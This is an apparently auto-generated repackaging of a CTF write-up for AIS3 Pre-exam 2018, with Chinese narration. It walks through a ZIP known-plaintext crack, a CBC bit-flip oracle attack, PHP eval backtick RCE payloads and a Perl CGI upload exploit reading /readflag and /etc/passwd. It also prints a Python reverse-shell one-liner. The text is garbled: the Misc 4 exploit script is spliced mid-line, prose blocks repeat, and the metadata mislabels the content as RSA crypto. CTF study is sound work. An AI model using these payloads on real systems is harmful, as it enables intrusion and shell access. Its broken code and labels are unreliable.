# AIS3 Pre-exam 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C22FA92A1FB64D66`
> Repository: balsn/ctf_writeup
> Original path: 20180601-ais3preexam/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180601-ais3preexam/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20180601 Ais 3 Preexam
**Difficulty:** 

## Description

這題給了一個圖片，想辦法找 flag。 圖一看就知道是假 flag，但還是手賤傳了一下然後被 server 嗆 incorrect (這次的解題平台還會紀錄 flag 錯誤次數XD)，再來就是圖片分析起手式 stegsolve，也沒什麼東西，而且這次一張超糊的 jpg。 看來不是藏在圖片中，接下來就是 strings, binwalk, foremost，用binwalk/foremost 可以抽出一個 zip 檔，但是這個 zip 被加密了。 雖然 zip 有被加密，但是檔名、資料夾結構、檔案大小沒有加密，我們發現裡面有 backup/Avengers_Infinity_War_Poster.jpg 跟 backup/flag ，這張 Avengers Infinity War Poster 把檔案名稱上網搜尋，可以找到 wiki 有一張檔案名稱一樣的，連大小都一樣，在這裡。 zip 有一種攻擊叫做 known-plaintext attack，在已知部份明文的情況下，可以算出壓縮檔案的密碼，這個在某一年 ais3 pre-exam 也出過，用 pkcrack 就可以解開。 把明文的 zip 跟路徑弄好之後執行以下指令，得到密碼為 asdfghjkl; 解開 zip 後得到 flag <REDACTED_FLAG>，但你以為這樣就結束了嗎？錯，這個 flag 是假的，送到解題平臺只會徒增 incorrect flag 的次數。 然後我就卡在這裡，嘗試在對原本的圖片做更詳細的分析、對 zip 做詳細檢查有沒有藏東西，但都一無所獲，看著解題人數有二三十人

## Concept

這題給了一個圖片，想辦法找 flag。 圖一看就知道是假 flag，但還是手賤傳了一下然後被 server 嗆 incorrect (這次的解題平台還會紀錄 flag 錯誤次數XD)，再來就是圖片分析起手式 stegsolve，也沒什麼東西，而且這次一張超糊的 jpg。 看來不是藏在圖片中，接下來就是 strings, binwalk, foremost，用binwalk/foremost 可以抽出一個 zip 檔，但是這個 zip 被加密了。 雖然 zip 有被加密，但是檔名、資料夾結構、檔案大小沒有加密，我們發現裡面有 backup/Avengers_Infinity_War_Poster.jpg 跟 backup/flag ，這張 Avengers Infinity War Poster 把檔案名稱上網搜尋，可以找到 wiki 有一張檔案名稱一樣的，連大小都一樣，在這裡。 zip 有一種攻擊叫做 known-plaintext attack，在已知部份明文的情況下，可以算出壓縮檔案的密碼，這個在某一年 ais3 pre-exam 也出過，用 pkcrack 就可以解開。 把明文的 zip 跟路徑弄好之後執行以下指令，得到密碼為 asdfghjkl; 解開 zip 後得到 flag <REDACTED_FLAG>，但你以為這樣就結束了嗎？錯，這個 flag 是假的，送到解題平臺只會徒增 incorrect flag 的次數。 然後我就卡在這裡，嘗試在對原本的圖片做更詳細的分析、對 zip 做詳細檢查有沒有藏東西，但都一無所獲，看著解題人數有二三十人

## Objective

Reproduce the documented solution for AIS3 Pre-exam 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Misc 2
- Misc 4
- Misc 4 (command 2)
- Web 2

## Tools

wget, netcat, python, pwntools, strings, file, binwalk, foremost, git, docker, audacity, sonic-visualiser, pycryptodome

## Phases

### analysis: Misc 2

這題給了一個圖片，想辦法找 flag。 圖一看就知道是假 flag，但還是手賤傳了一下然後被 server 嗆 incorrect (這次的解題平台還會紀錄 flag 錯誤次數XD)，再來就是圖片分析起手式 stegsolve，也沒什麼東西，而且這次一張超糊的 jpg。 看來不是藏在圖片中，接下來就是 strings, binwalk, foremost，用binwalk/foremost 可以抽出一個 zip 檔，但是這個 zip 被加密了。 雖然 zip 有被加密，但是檔名、資料夾結構、檔案大小沒有加密，我們發現裡面有 backup/Avengers_Infinity_War_Poster.jpg 跟 backup/flag ，這張 Avengers Infinity War Poster 把檔案名稱上網搜尋，可以找到 wiki 有一張檔案名稱一樣的，連大小都一樣，在這裡。 zip 有一種攻擊叫做 known-plaintext attack，在已知部份明文的情況下，可以算出壓縮檔案的密碼，這個在某一年 ais3 pre-exam 也出過，用 pkcrack 就可以解開。 把明文的

```bash
./pkcrack -C flag.zip -c "backup/Avengers_Infinity_War_Poster.jpg" -P plain.zip -p "backup/Avengers_Infinity_War_Poster.jpg"
```

### analysis: Misc 4

這題有點可惜，我賽後十分鐘才解出來，遠端的 nc 實在是太慢了 XD 先附上 server 的 code： 題目會有一個答案，然後你可以給他一個數字，透過 CBC 的特性改 IV 能夠翻轉不同 bit，server 會告訴你你的數字比他大還是比他小，如果一樣就可以拿到 flag，總共有 128 bits。 首先先想一下，我們有機會 bit by bit 猜嗎？ 如果第一個 bit 被我們猜中了，那我們在透過翻轉剩下的 127 bits，必定可以找到兩組數字，一組比答案大，一組比答案小；相反的如果我們第一個 bit 就猜錯，那無論怎麼翻轉剩下的 bits，都只會恆比答案大，或是恆比答案小。 舉例來說，我們一次翻兩個 bits，即 [00, 01] 與 [10, 11]，如果其中有一組出現一大一小，那我們可以確定該組的第一個 bit 是對的。如果沒有一組出現一大一小，只好一次翻三個 bits，即 [000, 001], [010, 011], [100,101], [110,111]，這四組之中若有一組出現一大一小，那我們可以確定該組的前兩個 bits 是對的。 那 worse case

```python
import os
from Crypto.Cipher import AES
from base64 import b64decode

key = os.urandom(16)
answer = int.from_bytes(os.urandom(16), 'big')

with open("flag", 'r') as data:
    flag = data.read().strip()

def decrypt(text):
    iv, text = text[:16], text[16:]
    aes = AES.new(key, AES.MODE_CBC, iv)
    return aes.decrypt(text)

print("===== Welcome to number game =====")

while True:
    number = decrypt(b64decode(input("guess : ").strip()))[:16]
    number = int.from_bytes(number, 'big')
    if number > answer: print("Too big")
    elif number < answer: print("Too small")
    else: print(flag)
```

### analysis: Misc 4 (command 2)

這題有點可惜，我賽後十分鐘才解出來，遠端的 nc 實在是太慢了 XD 先附上 server 的 code： 題目會有一個答案，然後你可以給他一個數字，透過 CBC 的特性改 IV 能夠翻轉不同 bit，server 會告訴你你的數字比他大還是比他小，如果一樣就可以拿到 flag，總共有 128 bits。 首先先想一下，我們有機會 bit by bit 猜嗎？ 如果第一個 bit 被我們猜中了，那我們在透過翻轉剩下的 127 bits，必定可以找到兩組數字，一組比答案大，一組比答案小；相反的如果我們第一個 bit 就猜錯，那無論怎麼翻轉剩下的 bits，都只會恆比答案大，或是恆比答案小。 舉例來說，我們一次翻兩個 bits，即 [00, 01] 與 [10, 11]，如果其中有一組出現一大一小，那我們可以確定該組的第一個 bit 是對的。如果沒有一組出現一大一小，只好一次翻三個 bits，即 [000, 001], [010, 011], [100,101], [110,111]，這四組之中若有一組出現一大一小，那我們可以確定該組的前兩個 bits 是對的。 那 worse case

```python
#!/usr/bin/env python3
# Python 3.6.5
from pwn import *
import base64
import string, os
from itertools import product

chars = string.digits + string.ascii_letters

def PoW(prefix):
    for i in product(*[chars for _ in range(5)]):
        x = prefix + ''.join(i)
        sha256 = hashlib.sha256()
        sha256.update(x.encode())
        if sha256.hexdigest()[:6] == '000000':
            return x
    raise RuntimeError("Unfortunately, PoW not found.")

def b64(n):
    return base64.b64encode(n.to_bytes(16, byteorder='big') + b'SlowpokeIsCute idx): # oh we fail
        print('fail')
        return None
    assert n & ((1<<(idx+1))-1) == 0
    for prefix in range(1<<prefix_bits):
        x = n | prefix<<(idx-prefix_bits+1)
        print(idx, prefix_bits)
        y = x | 1<<(idx-prefix_bits)
        if isSmall(x) != isSmall(y): # TADA !
            return (x, y), idx - prefix_bits - 1
    return guess(n, idx, prefix_bits+1)

s = remote('{target_ip}', 20004)
pow_str = s.recvuntil('x = ').decode()
x_prefix = pow_str.split("'")[1]
ans = PoW(x_prefix)
s.sendline(ans)

s.recvuntil('\n')
idx = 8*16-2
n0, n1 = 0, 1<<127
while True:
    res = guess(n0, idx)
    if not res:
        res = guess(n1, idx)
    assert res is not None
    (n0, n1), idx = res
    p(n0)
    p(n1)
```

### analysis: Web 2

沒記錯的話應該是掃 robots.txt 之類的找到 _hidden_flag_.php，這個頁面會用 js 讓你等十幾秒，時間到了會有按鈕跑出來進入下一個頁面，這個 js 被混淆過了： 事實上根本沒必要看，但我還是分析了一下，就只是 Math.random 隨機秒數之後產生 button，拿頁面上的參數送 post 去下一關。 再度觀察 header (thanks to @sces60107 的提醒)，header 會告知你有沒有拿到正確的 flag，所以寫 script 一直送 request，往下一關走，判斷 header 有沒有 flag 就好，總共送個一兩萬筆 request 就能拿到 flag。

```javascript
var _0x13ed=['getElementById','disp','setInterval','onload','clearInterval','innerHTML',''];(function(_0x4ff87b,_0x35e2bc){var _0x2c01be=function(_0x216360){while(--_0x216360){_0x4ff87b['push'](_0x4ff87b['shift']());}};_0x2c01be(++_0x35e2bc);}(_0x13ed,0x13f));var _0x5d44=function(_0x592680,_0x1e9b97){_0x592680=_0x592680-0x0;var _0x50206c=_0x13ed[_0x592680];return _0x50206c;};var left=0x0;var timer=null;var disp=null;function countdown(){left=left-0x1;if(timer!=null&&left==0x0){window[_0x5d44('0x0')](timer);timer=null;disp[_0x5d44('0x1')]=_0x5d44('0x2');}else{disp[_0x5d44('0x1')]='('+left+')';}}function setup(){disp=document[_0x5d44('0x3')](_0x5d44('0x4'));left=0xa+parseInt(Math['random']()*0xa);timer=window[_0x5d44('0x5')](countdown,0x3e8);disp[_0x5d44('0x1')]='('+left+')';}window[_0x5d44('0x6')]=setup;
```

### analysis: Web 3

題目 code 我沒存，但大致上是這樣: 16 個 byte 放到 die(" [PAYLOAD] "); 中去 eval，其中 payload 不能包含單雙引號。 稍微查一下 php 的特性，會發現 php double-quote string 可以放 dollar $ ，可以用來 expand variables，進一步測試發現還可以做 function call，參考這裡 的 "Complex (curly) syntax"。 然後 php backtick 可以用來 call shell，那目標明確：結合兩者直接拿 shell。 先來個測試的 payload，一般做 proof of concept 的測試我都是用 sleep 3, sh, cat /dev/urandom, yes 之類來看會不會 hang 住，進而測試 RCE 可能性。 果然真的睡了五秒才回，那可以 RCE 了，基本上可以拿 flag，但能不能拿到 reverse shell 呢？ 長度限制只有 16 bytes，reverse shell 的 payload 落落長很難在 16 bytes 內，那該怎麼

```php
<?php
highlight_file(__file__);
$_ = $_GET['🍣'];
if (stripos($_, '"') !== false || stripos($_, "'") !== false)
  die('GG');
eval('die("'.substr($_, 0, 16).'");');
```

### analysis: Web 3 (command 2)

題目 code 我沒存，但大致上是這樣: 16 個 byte 放到 die(" [PAYLOAD] "); 中去 eval，其中 payload 不能包含單雙引號。 稍微查一下 php 的特性，會發現 php double-quote string 可以放 dollar $ ，可以用來 expand variables，進一步測試發現還可以做 function call，參考這裡 的 "Complex (curly) syntax"。 然後 php backtick 可以用來 call shell，那目標明確：結合兩者直接拿 shell。 先來個測試的 payload，一般做 proof of concept 的測試我都是用 sleep 3, sh, cat /dev/urandom, yes 之類來看會不會 hang 住，進而測試 RCE 可能性。 果然真的睡了五秒才回，那可以 RCE 了，基本上可以拿 flag，但能不能拿到 reverse shell 呢？ 長度限制只有 16 bytes，reverse shell 的 payload 落落長很難在 16 bytes 內，那該怎麼

Documented artifact:
🍣=${`sleep 5`}

### analysis: Web 3 (command 3)

題目 code 我沒存，但大致上是這樣: 16 個 byte 放到 die(" [PAYLOAD] "); 中去 eval，其中 payload 不能包含單雙引號。 稍微查一下 php 的特性，會發現 php double-quote string 可以放 dollar $ ，可以用來 expand variables，進一步測試發現還可以做 function call，參考這裡 的 "Complex (curly) syntax"。 然後 php backtick 可以用來 call shell，那目標明確：結合兩者直接拿 shell。 先來個測試的 payload，一般做 proof of concept 的測試我都是用 sleep 3, sh, cat /dev/urandom, yes 之類來看會不會 hang 住，進而測試 RCE 可能性。 果然真的睡了五秒才回，那可以 RCE 了，基本上可以拿 flag，但能不能拿到 reverse shell 呢？ 長度限制只有 16 bytes，reverse shell 的 payload 落落長很難在 16 bytes 內，那該怎麼

Documented artifact:
🍣=${`$_GET[1]`}&1=RCE_PAYLOAD

### analysis: Web 4

先用 scanner 掃到 .git 後用 gitdumper 拿下來，可以看到 perl 的 source code: 看了我也不知道要幹麻，那就 Google 一下吧，翻了一下發現這題之前已經出過一模一樣的： https://dciets.com/writeups/2016/09/18/csaw-quals-ctf-2016-i-got-id/ https://tsublogs.wordpress.com/2016/09/18/606/ https://www.blackhat.com/docs/asia-16/materials/asia-16-Rubin-The-Perl-Jam-2-The-Camel-Strikes-Back.pdf 可以 RCE 基本上可以拿 flag，但能不能彈 reverse shell 呢？嘗試執行 reverse shell payload 卻發現 bash 馬上關掉，那只好用土一點的方法，先 wget 下載木馬，再執行 reverse shell，這次是 python 2.7 的 reverse shell 出完全一樣的題目好像不太好(?)

```perl
#!/usr/bin/perl
# My uploader!
use strict;
use warnings;
use CGI;
my $cgi = CGI->new;
print $cgi->header();
print "";
print "No BUG Q_____Q";
print "";
print "";
if( $cgi->upload('file') ) {
        my $file = $cgi->param('file');
        while() {
                print "$_";
        }
}
print "";
```

### analysis: Web 4 (command 2)

先用 scanner 掃到 .git 後用 gitdumper 拿下來，可以看到 perl 的 source code: 看了我也不知道要幹麻，那就 Google 一下吧，翻了一下發現這題之前已經出過一模一樣的： https://dciets.com/writeups/2016/09/18/csaw-quals-ctf-2016-i-got-id/ https://tsublogs.wordpress.com/2016/09/18/606/ https://www.blackhat.com/docs/asia-16/materials/asia-16-Rubin-The-Perl-Jam-2-The-Camel-Strikes-Back.pdf 可以 RCE 基本上可以拿 flag，但能不能彈 reverse shell 呢？嘗試執行 reverse shell payload 卻發現 bash 馬上關掉，那只好用土一點的方法，先 wget 下載木馬，再執行 reverse shell，這次是 python 2.7 的 reverse shell 出完全一樣的題目好像不太好(?)

```python
#!/usr/bin/env python3
# Python 3.6.5
import requests
import re

s = requests.session()

'''
1. To send multiple files, we have tp use list here
2. Each element is a tuple, (POST name, (filename, file content))
3. The filename of ARGV must be empty
'''

files = [('file', ('', 'ARGV')), ('file', ('filename1', 'content1'))]
while True:
    rce = 'sh -c /readflag|xxd|'
    r = s.post('http://{target_ip}:31334/cgi-bin/index.cgi?' + lfi_filepath, files=files)
    #print(r.text)
    print(re.findall(r'(.*)', r.text, re.S)[0])

'''
Raw payload:

POST /cgi-bin/index.cgi?/etc/passwd HTTP/1.1
Host: {target_ip}:31334
User-Agent: python-requests/2.18.4
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Length: 255
Content-Type: multipart/form-data; boundary=83b02634dc0d43e7992884eb46e3aed5

--83b02634dc0d43e7992884eb46e3aed5
Content-Disposition: form-data; name="file"; filename=""

ARGV
--83b02634dc0d43e7992884eb46e3aed5
Content-Disposition: form-data; name="file"; filename="filename1"

content1
--83b02634dc0d43e7992884eb46e3aed5--
'''
```

### analysis: Web 4 (command 3)

先用 scanner 掃到 .git 後用 gitdumper 拿下來，可以看到 perl 的 source code: 看了我也不知道要幹麻，那就 Google 一下吧，翻了一下發現這題之前已經出過一模一樣的： https://dciets.com/writeups/2016/09/18/csaw-quals-ctf-2016-i-got-id/ https://tsublogs.wordpress.com/2016/09/18/606/ https://www.blackhat.com/docs/asia-16/materials/asia-16-Rubin-The-Perl-Jam-2-The-Camel-Strikes-Back.pdf 可以 RCE 基本上可以拿 flag，但能不能彈 reverse shell 呢？嘗試執行 reverse shell payload 卻發現 bash 馬上關掉，那只好用土一點的方法，先 wget 下載木馬，再執行 reverse shell，這次是 python 2.7 的 reverse shell 出完全一樣的題目好像不太好(?)

```python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```

### analysis: Crypto 2

XOR 題： 因為他最後會把 key 加到 plain text 上，利用這個特性可以藉由 flag 開頭是 AIS3{推導出剩下的 bytes，基本上就是把 flag rotate 了 k 個 bytes，再跟 flag 本身 xor：

```python
#!/usr/bin/env python3                                                                                                                   
import os
import random

with open('flag', 'rb') as data:
    flag = data.read()
    assert(flag.startswith(b'AIS3{'))

def extend(key, L): 
    kL = len(key)
    return key * (L // kL) + key[:L % kL] 

def xor(X, Y): 
    return bytes([x ^ y for x, y in zip(X, Y)])

key = os.urandom(random.randint(8, 12))
plain = flag + key 
key = extend(key, len(plain))
cipher = xor(plain, key)

with open('flag-encrypted', 'wb') as data:
    data.write(cipher)
```

### analysis: Crypto 2 (command 2)

XOR 題： 因為他最後會把 key 加到 plain text 上，利用這個特性可以藉由 flag 開頭是 AIS3{推導出剩下的 bytes，基本上就是把 flag rotate 了 k 個 bytes，再跟 flag 本身 xor：

```python
#!/usr/bin/env python3
# Python 3.6.5

from pwn import xor

with open('flag.enc', 'rb') as f:
    c = f.read()

for key_len in range(8, 13):
    parts = []
    for i in range(len(c)//key_len + 1):
        parts.append(c[i*key_len: (i+1)*key_len])
        print(parts[-1].hex())
    #x ^ y = z
    x = [xor(i, j) for i, j in zip(b'AIS3{', c)] + [None for _ in range(key_len - len('AIS3{'))]
    right_rotate = len(parts[-1])
    y = x[-right_rotate:] + x[:-right_rotate]

    z = c[-key_len:]
    z = z[-right_rotate:] + z[:-right_rotate]
    z = [bytes([i]) for i in z]
    for i in range(key_len):
        if y[i] is None and x[i] is not None:
            y[i] = xor(z[i], x[i])
            if x[i-right_rotate] is None:
                x[i-right_rotate] = y[i]
        if x[i] is None and y[i] is not None:
            x[i] = xor(z[i], y[i])
            if y[(i+right_rotate)%key_len] is None:
                y[(i+right_rotate)%key_len] = x[i]

    print(xor(b''.join(x), c))
```

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20180601-ais3preexam/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20180601-ais3preexam/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
